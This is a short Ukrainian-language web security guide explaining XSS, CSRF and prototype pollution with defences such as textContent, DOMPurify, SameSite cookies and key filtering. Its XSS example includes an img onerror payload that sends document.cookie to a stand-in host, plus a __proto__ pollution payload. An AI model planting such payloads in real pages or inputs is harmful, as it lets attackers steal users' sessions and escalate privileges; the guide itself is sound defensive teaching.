## XSS: чужий скрипт на вашій сторінці

Міжсайтовий скриптинг стається, коли текст користувача потрапляє на сторінку як код:

```js
// a comment: <img src=x onerror="fetch('https://evil.example?c=' + document.cookie)">
el.innerHTML = comment;     // the script of the attacker runs with the rights of your user
el.textContent = comment;   // safe: shown as text
```

Захист:

1. `textContent` замість `innerHTML`; фреймворки екранують самі, доки ви не вживаєте `dangerouslySetInnerHTML` чи `v-html`.
2. Якщо потрібен HTML від користувача (редактор), очистьте його бібліотекою, наприклад DOMPurify.
3. Перевіряйте протокол посилань: `javascript:alert(1)` у `href` — теж код.
4. Заголовок **Content Security Policy** як друга лінія оборони.

## CSRF: запит від вашого імені

Ви увійшли в банк, а зловмисна сторінка тихо надсилає йому форму. Браузер додає ваше cookie. Захист: cookie з `SameSite`, CSRF-токени та жодних змін через GET.

## Забруднення прототипу

Необережне глибоке злиття чужого JSON може змінити **всі** об'єкти:

```js
function merge(target, source) {
  for (const key in source) {
    if (typeof source[key] === "object") merge((target[key] ??= {}), source[key]);
    else target[key] = source[key];
  }
}
merge({}, JSON.parse('{"__proto__": {"isAdmin": true}}'));
console.log({}.isAdmin); // true: every object in the program is an admin now
```

Пропускайте ключі `__proto__`, `constructor` і `prototype` або тримайте дані в `Map` чи `Object.create(null)`.

## Інші правила

- Усе у браузері видно: жодних секретних ключів у коді фронтенду.
- Посилання на чужі сайти з `target="_blank"`: сучасні браузери самі додають `rel="noopener"`.
- `postMessage`: перевіряйте `event.origin`.
- `npm audit`, lock-файл і якнайменше залежностей.
- Перевірки на клієнті — для зручності; права перевіряє сервер.
